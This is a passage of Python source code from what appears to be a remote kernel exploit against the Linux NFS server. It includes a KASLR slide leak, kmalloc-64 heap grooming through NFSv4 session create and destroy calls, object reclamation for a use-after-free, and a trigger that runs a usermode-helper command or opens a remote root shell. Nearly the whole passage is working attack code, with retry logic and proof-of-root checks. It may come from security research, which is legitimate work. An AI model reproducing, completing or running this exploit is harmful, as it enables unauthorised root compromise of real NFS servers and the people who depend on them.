                   total_candidates=acc["candidates"],
                   total_aligned=acc["aligned"],
                   total_triplets=acc["triplets"],
                   victims=acc["victims"])
    rec("gid_preflight", **{k: v for k, v in verdict.items() if k != "why"})
    return verdict


def run_endgame(ch, args):
    global TRIGGERED
    forced = os.environ.get("TF_SLIDE_FORCE", "")
    need_slide = not forced
    ch.p0()
    maxv = int(os.environ.get("TF_VICTIMS", "15"))
    slide, sv = None, {}
    if need_slide:
        # TF-A's groom on dedicated victims (the end-game victim cannot host
        # it: its page+1 carries no text pointers).  See remote_slide().
        if not getattr(ch, "_tf2_filled", False):
            ch.fill96(why="before the remote slide phase")
            ch._tf2_filled = True
        slide, sv = remote_slide(ch, int(os.environ.get("TF_SLIDE_VICTIMS", "8")))
        rec("slide_remote", slide=None if slide is None else hx(slide),
            info=sv, truth=hx(_slide_truth()))
        Z.need(slide is not None, "no remote slide after %s slide victim(s)",
               os.environ.get("TF_SLIDE_VICTIMS", "8"))
        need_slide = False
    if forced:
        # INSTRUMENT ONLY: exercise the end-game with the true slide and no
        # lottery.  A remote-only run never sets this.
        slide = _slide_truth() if forced == "truth" else int(forced, 0)
        rec("slide_forced", slide=hx(slide), src=forced, truth=hx(_slide_truth()))
        Z.need(slide is not None, "TF_SLIDE_FORCE=truth needs kallsyms")
    sid = offmap = trip = None
    w = t = ot = blob = None
    k = 0
    while k < maxv:
        try:
            sid = build_victim(ch, args, index=k)
        except (Z.Abort, C2.Refuse) as exc:
            rec("victim_skip", k=k, why=str(exc)[:200])
            k += 1
            continue
        offmap, _blob0, info = wire_map(ch, sid)
        if offmap is None:
            rec("victim_skip", k=k, why=str(info))
            k += 1
            continue
        ch.map_offsets(sid, offmap)
        rec("map", k=k, mapped=len(offmap), anchor=info.get("anchor"),
            anchor_off=hx(info.get("anchor_off")), records=info.get("records"))
        # Fail fast on a target that replaces our wire gids: the real
        # victim maps answer it with no extra allocation.  Counters
        # accumulate across victims; a blocked target aborts before the
        # (expensive) triplet hunt as soon as the evidence is decisive.
        if (PREFLIGHT and not getattr(ch, "_tf2_gid_census", False)
                and info.get("anchor_off") is not None):
            verdict = gid_census(ch, _blob0, offmap,
                                 info.get("anchor_off"), sid)
            if verdict.get("blocked") is not None:
                ch._tf2_gid_census = True
            if verdict.get("blocked"):
                # The target replaces the AUTH_UNIX gids, so the preserved
                # chain's kmalloc-64 triplet cannot exist.  Hand over to the
                # blocked branch (conn-page + usermode-helper) with the slide
                # already voted; it runs on its own fresh chain.  TF_BLOCKED=0
                # restores the old fail-fast diagnostic.
                if os.environ.get("TF_BLOCKED", "1") not in (
                        "0", "no", "false"):
                    log("[gid] blocked target -> blocked branch")
                    rec("blocked_dispatch", sid=sid.hex(), slide=hx(slide))
                    import blocked_chain
                    rc = blocked_chain.run(HOST, PORT, slide=slide)
                    # The blocked branch owns the heap it groomed: never let
                    # main() tear down this (unrelated) preserved chain.
                    TRIGGERED = True
                    return rc
                raise Z.Abort(verdict["why"])
        if KCX.on and KC_SESS:
            sl = KCX.sess(sid)
            if sl:
                kaddrs = [KCX.q(sl + 176 + 8 * q) for q in range(SLOTS)]
                base = kaddrs[0] & ~0xFFF
                mism = [q for q in range(SLOTS)
                        if (kaddrs[q] - base) != offmap.get(q) or
                        (kaddrs[q] & ~0xFFF) != base]
                pg = KCX.page(base) or {}
                rec("kc_map_check", k=k, bad=mism, n=len(mism),
                    wire_ok=not mism, page=hx(base), slot0=hx(kaddrs[0]),
                    page_inuse=pg.get("inuse"), page_objects=pg.get("objects"),
                    grid_ok=(sorted(a - base for a in kaddrs) ==
                             [0x60 * i for i in range(SLOTS)]),
                    page_shared=len({a & ~0xFFF for a in kaddrs}) == 1)
        # correction #1, the provable form of `len(bad) == 0`: the wire map is
        # a complete bijection onto the 0x60 grid (a single foreign object
        # breaks the chain, so the map could not be complete), and every writer
        # with no in-session successor must BE the top slot whose successor is
        # the page's 64-byte tail (offset 0xF60).  `len(bad) == 0` itself is
        # geometrically impossible on a saturated page (measured 0/N).
        badw = sorted(ch.foreign.get(sid, ()))
        tops = [bw for bw in badw if offmap.get(bw) == Z.SLOT_TOP_OFF]
        page_own = (not badw) or (len(badw) == 1 and tops == badw)
        stage("victim_page_own", page_own, k=k,
              bad=[dict(w=bw, off=hx(offmap.get(bw))) for bw in badw],
              len_bad=len(badw), mapped=len(offmap),
              grid=len(set(offmap.values())) == SLOTS)
        if not page_own:
            k += 1
            continue
        if need_slide and slide is None:
            slide, sv = vote_windows(ch, sid, offmap)
            if slide is None:
                log("[S] victim %d: no slide vote" % k)
        if slide is not None:
            try:
                ot, w, t = pick_anchor(ch, sid, offmap)
            except (Z.Abort, C2.Refuse) as exc:
                rec("anchor_skip", k=k, why=str(exc)[:200])
                ot = w = t = None
            if t is not None:
                blob, w, t = gradient_blob(ch, sid, offmap, ot)
                if KCX.on and KC_SESS:
                    sl = KCX.sess(sid)
                    if sl:
                        base = KCX.q(sl + 176) & ~0xFFF
                        mem = KCX.read(base + ot + OOB, 0x1000 - ot - OOB)
                        n = sum(1 for a, b in zip(blob[:len(mem)], mem)
                                if a == b)
                        rec("kc_blob", anchor=hx(ot), window=len(mem),
                            exact=n, frac=round(n / max(1, len(mem)), 5))
                trip, gis = triplets_from_blob(blob, offmap, ot)
                rec("triplets", anchor=hx(ot), k=k, n=len(trip),
                    list_=[dict(P=hx(x["P"]), offs=[hx(o) for o in x["offs"]],
                                idx=x["idx"]) for x in trip[:8]], n_gi=len(gis))
                if trip:
                    # the armed anchor successor `t` carries GROUP_INFO: a later
                    # store on it (free_slot of the triplet slot) would oops.
                    if cand_is_armed(trip, t):
                        rec("victim_skip", k=k, why="triplet slot is the armed "
                            "anchor successor %s" % t)
                        k += 1
                        continue
                    rec("victim_pick", k=k, sid=sid.hex(), slide=hx(slide),
                        truth=hx(_slide_truth()), info=sv)
                    break
        k += 1
    if need_slide and slide is None:
        stage("slide", False, victims=k, info=sv)
    Z.need(slide is not None, "no slide after %d victim(s): %s", k, sv)
    Z.need(trip, "no victim with a wire map + triplet after %d victim(s)", k)
    stage("slide", True, slide=hx(slide), victims=k + 1, info=sv,
          forced=bool(forced))

    # ---- the target: a triplet P, P+0x40, P+0x80 of live 14-gid gis -------
    cand = None
    if KCX.on:
        for c in trip:
            live = True
            for g in (c["P"], c["P"] + 0x40, c["P"] + 0x80):
                raw = KCX.read(g, 8)
                live &= struct.unpack_from("<I", raw, 4)[0] == 14
            if live:
                cand = c
                break
    if cand is None:
        cand = trip[0]
    P = cand["P"]
    jP = cand["idx"][0]
    # The two-store arm used by every oracle FREES the arm writer's own cred
    # (free_svc_cred -> put_group_info/kfree of w's group_info).  If w owns one
    # of the three triplet chunks, that kfree kills it before the DESTROY
    # (measured i20: kfree(P) -> kernel BUG at mm/slub.c:305 in
    # nfsd4_put_session_locked, P already free).  So the arm writer must not be
    # the owner of P, P+0x40 or P+0x80.
    Z.need(w not in cand["idx"], "the arm writer %s owns a triplet chunk "
           "(idx %s): rebuild the victim", w, cand["idx"])
    # wire-only proof that each of the three chunks still holds OUR LIVE
    # 14-gid group_info of that very slot (groups_equal on the real bytes):
    # 11002 iff the memory at G is exactly ident.gids(slot).
    trip_ok = []
    for _k, _g in enumerate((P, P + 0x40, P + 0x80)):
        _idx = cand["idx"][_k]
        _gids = sorted(ch.ident.gids(_idx))
        _m, _st = oracle(ch, sid, w, t, _g, 0x7777, 0x8888, _gids,
                         "trip%d" % _k)
        trip_ok.append(bool(_m))
    stage("trip_verify_remote", all(trip_ok), match=trip_ok)
    Z.need(all(trip_ok), "the triplet is not three live 14-gid group_infos of "
           "this session: %s", trip_ok)
    rec("trip_target", P=hx(P), gis=[hx(P), hx(P + 0x40), hx(P + 0x80)],
        offs=[hx(o) for o in cand["offs"]], idx=cand["idx"],
        same_page=len({g & ~0xFFF for g in (P, P + 0x40, P + 0x80)}) == 1,
        page_off=hx(P & 0xFFF),
        kc_live=(None if not KCX.on else [
            struct.unpack_from("<I", KCX.read(g, 8), 4)[0]
            for g in (P, P + 0x40, P + 0x80)]))
    cb = C2.KTEXT + slide + C2.CUMH_OFF
    sh = C2.KTEXT + slide + C2.SH_OFF
    name_A, name_S, name_T = M.build_payload(
        P, cb, sh, CMD.encode(), links="self",
        stamp=(P >> 8) & 0xFF or 0x5A, wait=M.UMH_WAIT_PROC, probe_ngroups=2)
    ngA = struct.unpack_from("<I", name_A, 4)[0]
    gidsA = list(struct.unpack_from("<%dI" % ngA, name_A, 8))
    rec("payloads", cmd=CMD, cb=hx(cb), path=hx(sh),
        A=name_A.hex(), S=name_S.hex(), T=name_T.hex(),
        ngroups_A=ngA, gids_A=gidsA)

    # ---- (d) the two vehicles, built AFTER the target, before any free ----
    # v1 frees A+0x80, A+0x40, A (head P) in ONE DESTROY; v2 frees the live
    # conn at P again (head P) so the three names can take P, P+0x40, P+0x80.
    # S2: free P+0x40 LATE, in its own vehicle, immediately before the
    # name_S allocation; the window in which P+0x40 sits at the freelist head
    # then shrinks to one DESTROY + one EXCHANGE_ID (TF_S2_LATE_S=0 restores
    # the historical vB=(P+0x40, P) order).
    LATE_S = os.environ.get("TF_S2_LATE_S", "1") in ("1", "yes", "true")
    vA = build_vehicle_verified(ch, "vA", [P + 0x80])
    vB = build_vehicle_verified(ch, "vB", [P] if LATE_S else [P + 0x40, P])
    vS = build_vehicle_verified(ch, "vS", [P + 0x40]) if LATE_S else None
    vC = build_vehicle_verified(ch, "vC", [P])
    vD = build_vehicle_verified(ch, "vD", [P + 0x80])

    # ---- sockets pre-connected: a TCP setup allocates, keep it out of the
    # critical window ----
    stats = ch.stats
    X = Z.Transport(HOST, PORT, stats, "X", timeout=RPC_TIMEOUT)
    NM = [Z.Transport(HOST, PORT, stats, "nm%d" % i, timeout=RPC_TIMEOUT)
          for i in range(3)]
    GX = Z.Transport(HOST, PORT, stats, "gate", timeout=RPC_TIMEOUT)
    log("[T] sockets pre-connected: X + 3 names + gate")

    # ---- gate0: P must be allocated right now ----------------------------
    GATE_GIDS = [0x5B5B0002]
    xid(GX, owner_name(0x6A6E0001, GATE_GIDS), label="gate_name")
    m0, _ = oracle(ch, sid, w, t, P, 0x7777, 0x8888, GATE_GIDS, "gate0")
    if m0:
        stage("gate0", False, why="P was already free: a name landed in it")
        return 2
    stage("gate0", True, why="P does not hold the gate pattern")

    # ---- the conn's session: a DEDICATED clientid (see conn_control) ------
    # It MUST be created before P is freed: its EXCHANGE_ID/CREATE_SESSION
    # allocate kmalloc-64 objects that would otherwise take P.
    conn_sid = conn_control(ch)

    # ---- 1. vA frees P+0x80 alone: the page-activity probe ---------------
    # NO free_slot() anywhere: a store on a victim slot runs free_svc_cred()
    # on a cred whose cr_principal can be reply-copy garbage (measured:
    # __slab_free+0x21b, CR2 = a user address).  Every free below is a
    # DESTROY of a session whose slots were forged by OUR tag (principal =
    # the target, cr_group_info = 0), i.e. a clean kfree(target).
    fr = destroy_vehicle(ch, vA, (P + 0x80,), "vA")
    st = kc_chunk(P + 0x80, "after_vA")
    stage("free_march_target", st is None or st["freed"],
          freed=[[hx(a), f] for a, f in fr], kc=st)

    # ---- 2. MARCH (fatal on miss): the page-activity proof ---------------
    MG = [0x5D5D0004]
    hit_at = None
    for q in range(MARCH_BUDGET):
        xid(GX, owner_name(0x7C7D0000 + q, MG), label="march_name")
        hit, _ = oracle(ch, sid, w, t, P + 0x80, 0x7777, 0x8888, MG,
                        "march%d" % q, quiet=True)
        if hit:
            hit_at = q + 1
            break
    rec("march", allocations=hit_at, budget=MARCH_BUDGET, G=hx(P + 0x80),
        page_off=hx(P & 0xFFF), strict=STRICT_MARCH,
        kc_page=(KCX.page(P) if KCX.on else None))
    if hit_at is None:
        stage("march", False, budget=MARCH_BUDGET)
        if STRICT_MARCH:
            log("[!] march missed in %d allocations: the page was never "
                "reactivated, refusing to go on" % MARCH_BUDGET)
            return 3
    else:
        stage("march", True, allocations=hit_at)

    # ---- 3. free P+0x40, P (descending) with ONE DESTROY -----------------
    fr = destroy_vehicle(ch, vB, (P + 0x40, P), "vB")
    ok1 = all(f for _a, f in fr) if fr else None
    stage("free_pair_by_destroy", ok1 is not False,
          freed=[[hx(a), f] for a, f in fr])

    # ---- 4. the conn: SEQUENCE on X, first kmalloc-64 = alloc_conn() -----
    conn_by_sequence(ch, X, "conn", sid=conn_sid)
    time.sleep(0.02)
    cc = kc_conn(P, ch, "conn")
    stage("conn_at_P", cc is None or cc["P_is_conn"],
          why=None if cc is None else dict(cb=cc["cb"], head_is_u=cc["head_is_u"],
                                           self_link=cc["self_link"]))
    if cc is not None and not cc["P_is_conn"]:
        log("[!] P is not the conn: the conn was allocated elsewhere")
        return 4

    # ---- 5. name_S takes P+0x40 (freelist head after alloc_conn took P) --
    def take(idx, nm, lab):
        if IMPL_NAMES and lab in ("A", "S"):
            stx, ost = xid_impl(NM[idx], nm, label="name_" + lab)
        else:
            stx, ost = xid(NM[idx], nm, label="name_" + lab)
        rec("reclaim", label=lab, rpc=stx, status=ost, name=nm.hex())
        Z.need(ost in (0, None), "EXCHANGE_ID %s -> %s", lab, ost)

    if vS is not None:
        frS = destroy_vehicle(ch, vS, (P + 0x40,), "vS")
        stage("free_S_by_destroy", (not frS) or all(f for _a, f in frS),
              freed=[[hx(a), f] for a, f in frS])
    if DEBUG_DROP_S:
        log("[X] TF_DEBUG_DROP_S: S chunk deliberately not placed")
    else:
        take(1, name_S, "S")

    # ---- 6. free the live conn at P (ONE DESTROY, no alloc_conn) --------
    fr2 = destroy_vehicle(ch, vC, (P,), "vC")
    ok2 = all(f for _a, f in fr2) if fr2 else None
    stage("freeP_by_destroy", ok2 is not False, freed=[[hx(a), f] for a, f in fr2])
    if ok2 is False:
        return 5
    # ---- 7. name_A takes P (LIFO head), then free + reclaim P+0x80 ------
    take(0, name_A, "A")
    fr3 = destroy_vehicle(ch, vD, (P + 0x80,), "vD")
    ok3 = all(f for _a, f in fr3) if fr3 else None
    stage("free_T_by_destroy", ok3 is not False,
          freed=[[hx(a), f] for a, f in fr3])
    # T: a 64-byte IMPLEMENTER DOMAIN on a fresh client (NOT a cl_name; see
    # xid_impl).  cl_nii_domain is kmemdup'd at the freelist head (P+0x80).
    stx, ost = xid_impl(NM[2], name_T, label="tchunk")
    rec("tchunk", rpc=stx, status=ost, exact=name_T.hex())
    Z.need(ost in (0, None), "EXCHANGE_ID(impl_id) -> %s", ost)
    if KCX.on:
        for g, nm, lab in ((P, name_A, "A"), (P + 0x40, name_S, "S"),
                           (P + 0x80, name_T, "T")):
            raw = KCX.read(g, CN)
            rec("kc_place", label=lab, addr=hx(g), exact=(raw == nm),
                eq=sum(1 for a, b in zip(raw, nm) if a == b), raw=raw.hex())

    # ---- 7. the wire gate on chunk A (layout_A is probe-friendly) -------
    mA, stA = oracle(ch, sid, w, t, P, 0x7777, 0x8888, gidsA, "post_A")
    mX, stX = oracle(ch, sid, w, t, P + 0x40, 0x7777, 0x8888, gidsA, "post_x")
    rec("post_gate", A_at_P=mA, crossed_at_P40=mX, statuses=[stA, stX],
        ok=bool(mA) and not mX)
    if not mA:
        stage("post_gate", False, why="name_A is not at P")
        return 6
    stage("post_gate", True, crossed_at_P40=mX)

    # ---- 8. trigger ------------------------------------------------------
    if NO_TRIGGER:
        rec("trigger", skipped=True)
        return 0
    ls = SHELL_LS if PAYLOAD == "shell" else None
    log("[T] closing socket X (XPT_CLOSE -> svc_delete_xprt -> call_xpt_users)")
    TRIGGERED = True
    # A stale proof from an earlier run must not be mistaken for success; the
    # helper appends a fresh UUID, so the content changes on every execution.
    baseline = _proof_any()
    X.close()
    t_trig = time.time()
    proof, proof_src = None, None
    deadline = time.time() + 10.0
    i = 0
    while time.time() < deadline:
        time.sleep(0.1)
        txt = _proof_local()
        src = "local"
        if not txt and i % 5 == 0:
            txt = _proof_remote()
            src = "nfs"
        i += 1
        if txt and txt != baseline:
            proof, proof_src = txt, src
            break
    sh_text = shell_take(ls) if ls is not None else None
    sh_root = bool(sh_text) and "uid=0" in sh_text
    rec("trigger", closed=True, latency=round(time.time() - t_trig, 3),
        proof=proof, proof_src=proof_src, shell=bool(sh_text), shell_root=sh_root)
    # In shell mode the authenticated root shell IS the proof: a helper that
    # fires during nfsd's 90 s grace leaves p unreadable over NFS (OPEN is
    # refused), but the callback still reaches us.
    stage("trigger", bool(proof) or sh_root)
    [s.close() for s in NM]
    GX.close()
    banner = proof
    if not banner and sh_root:
        idl = next((ln for ln in sh_text.splitlines() if ln.startswith("uid=0")), "")
        capl = next((ln.strip() for ln in sh_text.splitlines()
                     if ln.startswith("CapEff")), "")
        banner = "\n".join(x for x in (idl, capl) if x)
    if banner:
        _banner(banner)
        rec("root", id=banner.splitlines()[0], proof_src=proof_src,
            shell=sh_root,
            caps=next((ln.strip() for ln in banner.splitlines()
                       if ln.startswith("CapEff")), ""))
        log("full proof (read via %s):" % (proof_src or "shell"))
        log(banner)
    else:
        log("[!] trigger sent, no proof appeared (local or NFS read)")
    if ls is not None:
        ok = sh_root
        log("[SH] shell mode: %s" % ("ROOT SHELL OK" if ok else "FAILED"))
        return 0 if ok else 7
    return 0 if proof else 7


def _slide_truth():
    if not SYMS or "_text" not in SYMS:
        return None
    return SYMS["_text"] - C2.KTEXT


def run_bigwin(ch, args):
    """How far can one replay read?  arm the TOP slot with a forged datalen."""
    ch.p0()
    sid = build_victim(ch, args)
    offmap, blob0, info = wire_map(ch, sid)
    Z.need(offmap is not None, "no wire map: %s", info)
    ch.map_offsets(sid, offmap)
    ot, w, t = pick_anchor(ch, sid, offmap, min_above=0)
    Z.need(t is not None, "no top anchor")
    ch.arm_candidate(sid, w)
    st, body, full = replay(ch, sid, t, label="bigwin")
    rec("bigwin", anchor=hx(ot), datalen=ARM_DATALEN, status=st,
        name=Z.status_name(st), reply=len(full), body=len(body))
    if st != Z.E_REPLAY_CACHE or len(full) < 5000:
        return 1
    blob = full[80:]
    lo, hi = 0xffffffff80000000, 0xffffffffc0000000
    n_txt = sum(1 for i in range(0, len(blob) - 8, 8)
                if lo <= struct.unpack_from("<Q", blob, i)[0] < hi)
    rec("bigwin_scan", bytes=len(blob), text_words=n_txt)
    if KCX.on:
        sl = KCX.sess(sid)
        base = KCX.q(sl + 176) & ~0xFFF
        start = base + ot + OOB
        mem = KCX.read(start, min(len(blob), 0x8000))
        n = sum(1 for a, b in zip(blob[:len(mem)], mem) if a == b)
        rec("bigwin_kc", window=len(mem), exact=n,
            frac=round(n / max(1, len(mem)), 5),
            pages=round(len(mem) / 4096.0, 2))
        # how many text words in the next 4 pages?
        raw = KCX.read(start, 0x4000)
        rec("bigwin_kc_pages", pages=4,
            text_words=sum(1 for i in range(0, 0x4000 - 8, 8)
                           if lo <= struct.unpack_from("<Q", raw, i)[0] < hi))
    if len(blob) > 5000:
        sl_, info = Z.vote_slide(blob, ch.p.slide_profile, blind=False)
        rec("bigwin_vote", slide=None if sl_ is None else hx(sl_),
            hits=info.get("best_hits"), words=info.get("n_words"),
            reason=info.get("reason"), truth=hx(_slide_truth()))
    return 0


def run_march(ch, args):
    """Mission step 6: the walking law, measured from the wire only.
    free(P) -> EXCHANGE_ID names until the groups_equal oracle sees P."""
    sid = build_victim(ch, args)
    offmap, blob0, info = wire_map(ch, sid)
    Z.need(offmap is not None, "no wire map: %s", info)
    ch.map_offsets(sid, offmap)
    blob, w, t = gradient_blob(ch, sid, offmap, ANCHOR)
    trips, gis = triplets_from_blob(blob, offmap, ANCHOR)
    Z.need(trips, "no triplet in the window")
    P = trips[0]["P"]
    jP = trips[0]["idx"][0]
    rec("march_target", P=hx(P), page_off=hx(P & 0xFFF), n=len(trips))
    gids = [0x5D5D0004]
    MX = Z.Transport(HOST, PORT, ch.stats, "march")
    stf, qf, tried = free_slot(ch, sid, jP, "freeP")
    Z.need(stf == Z.E_OK, "free of P failed (%s)", tried)
    if KCX.on:
        raw = KCX.read(P, CN)
        rec("kc_march_free", page=KCX.page(P), raw=raw.hex())
    for k in range(MARCH_BUDGET):
        xid(MX, owner_name(0x7C7D0000 + k, gids), label="march_name")
        hit, _ = oracle(ch, sid, w, t, P, 0x7777, 0x8888, gids, "march%d" % k)
        if hit:
            rec("march", allocations=k + 1, P=hx(P), page_off=hx(P & 0xFFF),
                truth_page_inuse=(KCX.page(P) if KCX.on else None))
            MX.close()
            return 0
    rec("march", allocations=None, budget=MARCH_BUDGET, P=hx(P),
        kc_page=(KCX.page(P) if KCX.on else None))
    MX.close()
    return 1


def run_slideonly(ch):
    """S1 measurement mode: p0 + fill + N slide victims, never stop on accept.
    Records the per-victim result and a Wilson interval for the accept rate.
    Remote-only when TF_KC=0; TF_KC=1 annotates truth (instrument only)."""
    cfg = _s1_cfg()
    ch.p0()
    if not getattr(ch, "_tf2_filled", False):
        ch.fill96(why="before the S1 slide-rate victims")
        ch._tf2_filled = True
    n = int(os.environ.get("TF_SLIDE_N", "24"))
    t0 = time.time()
    for u in range(cfg["warmup"]):
        slu, _svu = s1_one_victim(ch, -1 - u, cfg)
        rec("slide_warmup", u=u, accept=(slu is not None))
    acc = 0
    rows = []
    for k in range(n):
        if k and cfg["dummy"]:
            for d in range(cfg["dummy"]):
                try:
                    ch.cn.create_session(ch.p.maxresp_cached, SLOTS,
                                         "dummy%02d" % d)
                except Exception:                            # noqa: BLE001
                    break
        sl, sv = s1_one_victim(ch, k, cfg)
        ok = sl is not None
        acc += 1 if ok else 0
        truth = _slide_truth()
        rows.append(dict(k=k, accept=ok,
                         exact=(None if (sl is None or truth is None)
                                else sl == truth)))
        rec("slide_rate", k=k, accept=ok, slide=None if sl is None else hx(sl),
            truth=hx(truth), t=round(time.time() - t0, 2))
    ph = (acc + 0.0) / n if n else 0.0
    rec("slide_rate_sum", n=n, accept=acc, rate=round(ph, 4),
        seconds=round(time.time() - t0, 2),
        cfg={kk: vv for kk, vv in cfg.items()},
        false=sum(1 for r in rows if r["exact"] is False))
    log("[S1] slide rate %d/%d = %.1f%% in %.1fs (cfg %s)"
        % (acc, n, 100 * ph, time.time() - t0,
           {kk: vv for kk, vv in cfg.items() if vv}))
    return 0


def _new_chain():
    p = Z.make_params(HOST, PORT, victim_slots=SLOTS, vehicle_slots=SLOTS,
                      nfsd_threads=256, temp_conn_cap=20,
                      maxresp_cached=Z.MAXRESP_CACHED, min_pairs=8,
                      discovery_marks=DISC_MARKS)
    ch = TF2Chain(p, log=log, fill=FILL, sacrifice=SAC, guard=GUARD)
    install_mark_cred(ch)
    for _sock in (getattr(ch.cn, "t", None),):
        if _sock is not None:
            try:
                _sock.s.settimeout(RPC_TIMEOUT)
            except OSError:
                pass
    return ch


def _target_alive(timeout=3.0):
    import socket as _sock
    try:
        _c = _sock.create_connection((HOST, PORT), timeout=timeout)
        _c.close()
        return True
    except OSError:
        return False


def _drop_chain(ch):
    """Close every socket of a chain that never reached the trigger."""
    for s in list(getattr(ch, "socks", [])) + list(getattr(ch, "nm", [])):
        try:
            s.close()
        except Exception:                                    # noqa: BLE001
            pass


def main():
    global TRIGGERED, SHELL_LS
    if os.environ.get("TF_EXPORT_DIR"):
        install_helper()
    sh_port = 0
    if PAYLOAD == "shell":
        SHELL_LS, sh_port = shell_arm()
    log("[*] tf2_endgame2 host=%s:%d mode=%s kc=%s boot=%s jsonl=%s retries=%d"
        % (HOST, PORT, MODE, KCX.on, BOOT_ID, JSONL, RETRIES))
    last_rc, ch = 9, None
    for attempt in range(RETRIES):
        if PAYLOAD == "shell":
            # Outside the critical window: this only has to reach the export
            # before the helper runs, not just before close(X).
            shell_publish(SHELL_CONNECT, sh_port)
        ch = _new_chain()
        rec("env", host=HOST, port=PORT, mode=MODE, kc=KCX.on, fill=FILL,
            guard=GUARD, sac=SAC, anchor=hx(ANCHOR), cmd=CMD, proof=PROOF,
            attempt=attempt, retries=RETRIES,
            page_offset_base=hx(PAGE_OFF), vmemmap_base=hx(VMEMMAP),
            text=hx(SYMS.get("_text")), slide_truth=hx(_slide_truth()))
        rc = 9
        try:
            if MODE == "slideonly":
                rc = run_slideonly(ch)
            elif MODE in ("march", "probe"):
                rc = run_march(ch, None)
            elif MODE == "bigwin":
                rc = run_bigwin(ch, None)
            else:
                rc = run_endgame(ch, None)
        except Exception as exc:                            # noqa: BLE001
            import traceback
            traceback.print_exc()
            rec("abort", attempt=attempt, error=repr(exc))
            rc = 1
        finally:
            last_rc = rc
            rec("attempt", attempt=attempt, rc=rc, triggered=TRIGGERED,
                stages=STAGES, marks=ch.marks, arms=ch.arms, probes=ch.probes)
            if not TRIGGERED:
                _drop_chain(ch)
            STAGES[:] = []
        retry = rc != 0 and attempt + 1 < RETRIES
        if rc == 0:
            break
        if TRIGGERED:
            if not (retry and RETRY_TRIGGER):
                break
            if not _target_alive():
                log("[retry] trigger produced no proof and the target no "
                    "longer answers: stopping")
                break
            log("[retry] trigger produced no proof but the target answers: "
                "rebuilding the chain (attempt %d/%d)"
                % (attempt + 2, RETRIES))
            TRIGGERED = False
            continue
        log("[retry] attempt %d/%d failed (rc=%d, no trigger sent): "
            "rebuilding the chain" % (attempt + 1, RETRIES, rc))
    rec("done", rc=last_rc, rpc=ch.stats, marks=ch.marks, arms=ch.arms,
        probes=ch.probes, stages=STAGES, strict_march=STRICT_MARCH,
        march_budget=MARCH_BUDGET, attempts=RETRIES, triggered=TRIGGERED)
    return last_rc


if __name__ == "__main__":
    sys.exit(main())
